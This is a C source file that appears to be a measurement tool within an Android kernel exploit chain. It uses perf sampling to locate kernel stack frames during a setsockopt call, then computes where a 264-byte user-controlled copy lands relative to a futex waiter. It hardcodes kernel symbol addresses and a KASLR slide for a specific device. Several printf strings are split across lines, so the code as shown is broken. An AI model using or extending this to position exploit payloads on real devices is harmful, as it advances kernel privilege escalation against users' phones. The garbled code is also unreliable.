/* measure_y7s.c — bring-up instrument for the y7s G3 window.
 *
 * WHY THIS EXISTS
 *   The 264-byte MCAST_JOIN_SOURCE_GROUP copy lands in do_ipv6_setsockopt's
 *   frame at SP+0x30, but the *depth* of that frame below the syscall entry
 *   point depends on every caller in the chain (sys_setsockopt ->
 *   sock_common_setsockopt -> udp_setsockopt -> ipv6_setsockopt ->
 *   do_ipv6_setsockopt).  Guessing frame sizes from prologues is exactly how
 *   the first G3 run missed the window.  This tool measures the real SP of
 *   each of those frames with perf SAMPLE_REGS_INTR on its own thread.
 *
 *   E (the syscall-frame base) is in-page 0x3EC0 by construction
 *   (S_FRAME_SIZE = 0x140, THREAD_SIZE = 0x4000).  So the in-page SP of
 *   do_ipv6_setsockopt gives the window directly:
 *       W (greqs) = E - (0x3EC0 - (sp_in_page + 0x30)) = sp + 0x30
 *   and the distance from W to the futex waiter (which the crash dump pinned
 *   at E-0x1E0) is the layout delta the slot table must use.
 *
 * SAFETY
 *   Pure read-side: one UDP socket, setsockopt(MCAST_JOIN_SOURCE_GROUP) with a
 *   buffer whose address family is 0, so the kernel copies 264 bytes into its
 *   own stack and returns -EADDRNOTAVAIL.  No futex, no stamp, no kernel state
 *   change, no writes to any window.
 *
 * Build:
 *   clang --target=aarch64-linux-android24 -O2 -Wall -o bin/g4y7s_measure \
 *         src/measure_y7s.c
 */
#define _GNU_SOURCE

#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define KERNEL_SLIDE    0xa06000000ULL   /* per boot; --slide overrides */
#define STATIC_BASE     0xffffff8008000000ULL

#define SYM_SYS_SETSOCKOPT   0xffffff8008f1390cULL
#define SYM_UDP_SETSOCKOPT   0xffffff8008ff4f9cULL
#define SYM_IPV6_SETSOCKOPT  0xffffff8009068664ULL
#define SYM_DO_IPV6_SETSOCK  0xffffff800906871cULL
#define SYM_DO_FUTEX         0xffffff80081889ccULL
#define SYM_SYS_FUTEX        0xffffff800818c8ccULL


static uint64_t g_text;      /* runtime _text */
static uint64_t g_slide;

static uint64_t slide_of(uint64_t static_sym) { return static_sym + g_slide; }

static long perf_open(struct perf_event_attr *a)
{
    return syscall(__NR_perf_event_open, a, 0, -1, -1, 0);
}

struct frame_stat {
    const char *name;
    uint64_t addr;
    uint64_t span;
    int count;
    uint64_t sp_min, sp_max;
    uint64_t ip_min_off, ip_max_off;
};

int main(int argc, char **argv)
{
    struct perf_event_attr a;
    struct frame_stat fs[4];
    int i, fd, zfd = -1;
    size_t pgsz;
    void *ring;
    volatile struct perf_event_mmap_page *mp;
    unsigned char *base;
    uint64_t mask, tail = 0;
    int sock, iters = 4000;
    unsigned char buf[264];
    int seen_total = 0;
    uint64_t wall_ms = 4000, t0;
    uint32_t self_tid = (uint32_t)syscall(SYS_gettid);
    uint32_t self_pid = (uint32_t)getpid();

    g_slide = KERNEL_SLIDE;
    g_text = STATIC_BASE + g_slide;
    for (i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--slide") && i + 1 < argc)
            g_slide = strtoull(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--ms") && i + 1 < argc)
            wall_ms = strtoull(argv[++i], NULL, 0);
        else if (!strcmp(argv[i], "--iters") && i + 1 < argc)
            iters = atoi(argv[++i]);
    }

    fs[0].name = "sys_setsockopt";      fs[0].addr = slide_of(SYM_SYS_SETSOCKOPT); fs[0].span = 0x300;
    fs[1].name = "udp_setsockopt";      fs[1].addr = slide_of(SYM_UDP_SETSOCKOPT); fs[1].span = 0x300;
    fs[2].name = "ipv6_setsockopt";     fs[2].addr = slide_of(SYM_IPV6_SETSOCKOPT); fs[2].span = 0xB8;
    fs[3].name = "do_ipv6_setsockopt";  fs[3].addr = slide_of(SYM_DO_IPV6_SETSOCK); fs[3].span = 0x13F8;
    for (i = 0; i < 4; i++) {
        fs[i].count = 0;
        fs[i].sp_min = ~0ULL;
        fs[i].ip_min_off = ~0ULL;
    }

    printf("slide=%#llx  runtime do_ipv6_setsockopt=%#llx\n",
           (unsigned long long)g_slide,
           (unsigned long long)fs[3].addr);

    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.type = PERF_TYPE_SOFTWARE;
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 10000;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = (1ULL << 31 /*SP*/) | (1ULL << 32 /*PC*/);
    a.exclude_kernel = 0;
    a.watermark = 1;
    a.wakeup_watermark = 1;

    fd = (int)perf_open(&a);
    if (fd < 0) {
        printf("perf open errno=%d\n", errno);
        return 1;
    }
    pgsz = (size_t)sysconf(_SC_PAGESIZE);
    ring = mmap(NULL, 3 * pgsz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (ring == MAP_FAILED) {
        printf("mmap errno=%d\n", errno);
        return 1;
    }
    mp = (volatile struct perf_event_mmap_page *)ring;
    base = (unsigned char *)ring + pgsz;
    mask = 2 * pgsz - 1;

    memset(buf, 0, sizeof(buf));    /* gsr_group.ss_family == 0 -> -EADDRNOTAVAIL */

    sock = socket(AF_INET6, SOCK_DGRAM, 0);
    if (sock < 0) {
        printf("socket errno=%d\n", errno);
        return 1;
    }
    zfd = open("/dev/zero", O_RDONLY);

    { struct timespec ts0; clock_gettime(CLOCK_MONOTONIC, &ts0);
      t0 = (uint64_t)ts0.tv_sec * 1000ULL + (uint64_t)ts0.tv_nsec / 1000000ULL; }
    for (i = 0; i < iters; i++) {
        uint64_t head;
        struct timespec tsn;
        if ((i & 63) == 0) {
            clock_gettime(CLOCK_MONOTONIC, &tsn);
            if ((uint64_t)tsn.tv_sec * 1000ULL + (uint64_t)tsn.tv_nsec / 1000000ULL - t0 > wall_ms)
                break;
        }
        ssize_t r;
        int rc;

        if (zfd >= 0 && (i & 7) == 0) { r = read(zfd, buf, 0); (void)r; }
        errno = 0;
        rc = setsockopt(sock, IPPROTO_IPV6, 46 /*MCAST_JOIN_SOURCE_GROUP*/,
                        buf, (socklen_t)sizeof(buf));
        if (rc == 0) printf("unexpected setsockopt success\n");
        else if (errno != EADDRNOTAVAIL) {
            printf("setsockopt errno=%d (expected %d)\n", errno, EADDRNOTAVAIL);
            break;
        }

        __sync_synchronize();
        head = mp->data_head;
        __sync_synchronize();
        while (tail != head) {
            uint64_t off = tail & mask;
            unsigned char rec[64];
            size_t first = 2 * pgsz - (size_t)off;
            struct { uint32_t type; uint16_t misc; uint16_t size; } h;
            if (first > sizeof(rec)) first = sizeof(rec);
            memcpy(rec, base + off, first);
            if (first < sizeof(rec))
                memcpy(rec + first, base, sizeof(rec) - first);
            memcpy(&h, rec, sizeof(h));
            if (h.size < 8 || h.size > sizeof(rec)) break;
            if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
                uint64_t ip, tidw, abi, sp;
                int k;
                memcpy(&ip, rec + 8, 8);
                memcpy(&tidw, rec + 16, 8);
                memcpy(&abi, rec + 24, 8);
                memcpy(&sp, rec + 32, 8);
                seen_total++;
                if ((uint32_t)(tidw & 0xFFFFFFFFu) == self_pid &&
                    (uint32_t)(tidw >> 32) == self_tid && abi == 2) {
                    for (k = 0; k < 4; k++) {
                        if (ip >= fs[k].addr && ip < fs[k].addr + fs[k].span &&
                            sp >= 0xFFFFFF8000000000ULL) {
                            uint64_t off2 = ip - fs[k].addr;
                            fs[k].count++;
                            if (sp < fs[k].sp_min) fs[k].sp_min = sp;
                            if (sp > fs[k].sp_max) fs[k].sp_max = sp;
                            if (off2 < fs[k].ip_min_off) fs[k].ip_min_off = off2;
                            if (off2 > fs[k].ip_max_off) fs[k].ip_max_off = off2;
                        }
                    }
                }
            }
            tail += h.size;
        }
        mp->data_tail = tail;   /* without this the ring fills once and the
                                 * kernel drops every later sample */
    }

    if (zfd >= 0) close(zfd);
    close(sock);
    munmap(ring, 3 * pgsz);
    (void)ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    close(fd);

    printf("samples_total=%d  (raw records seen)\n", seen_total);
    printf("slide=%#llx samples=%d
", (unsigned long long)g_slide, seen_total);
    printf("per-function unique (ip_off_from_fn << 0 | sp_in_page) histogram:
");
    {
        uint64_t key[128]; int cnt[128]; int nk = 0; int k2, m;
        for (k2 = 0; k2 < 4; k2++) {
            if (!fs[k2].count) continue;
            printf("  %-20s n=%d sp_in_page=%#llx..%#llx ip_off=%#llx..%#llx
",
                   fs[k2].name, fs[k2].count,
                   (unsigned long long)(fs[k2].sp_min & 0x3FFFULL),
                   (unsigned long long)(fs[k2].sp_max & 0x3FFFULL),
                   (unsigned long long)fs[k2].ip_min_off,
                   (unsigned long long)fs[k2].ip_max_off);
        }
        for (m = 0; m < nk; m++) (void)key[m], (void)cnt[m];
    }

    if (fs[3].count) {
        /* do_ipv6_setsockopt's SP is constant for the whole body; the 264-byte
         * copy goes to SP+0x30 (verified: "add x0, sp, #0x30" before
         * __arch_copy_from_user, w2 = #0x108). */
        uint64_t sp = fs[3].sp_min;
        uint64_t greqs = sp + 0x30;
        uint64_t e = (sp & ~0x3FFFULL) + 0x3EC0ULL;
        printf("\nWIN  greqs(=W) = %#llx   in-page=%#llx\n",
               (unsigned long long)greqs, (unsigned long long)(greqs & 0x3FFFULL));
        printf("WIN  E         = %#llx   (in-page 0x3ec0)\n", (unsigned long long)e);
        printf("WIN  depth below E = %#llx\n", (unsigned long long)(e - greqs));
        printf("WIN  waiter (E-0x1e0) = %#llx   greqs_to_waiter = %#llx\n",
               (unsigned long long)(e - 0x1E0ULL),
               (unsigned long long)((e - 0x1E0ULL) - greqs));
    }
    return 0;
}
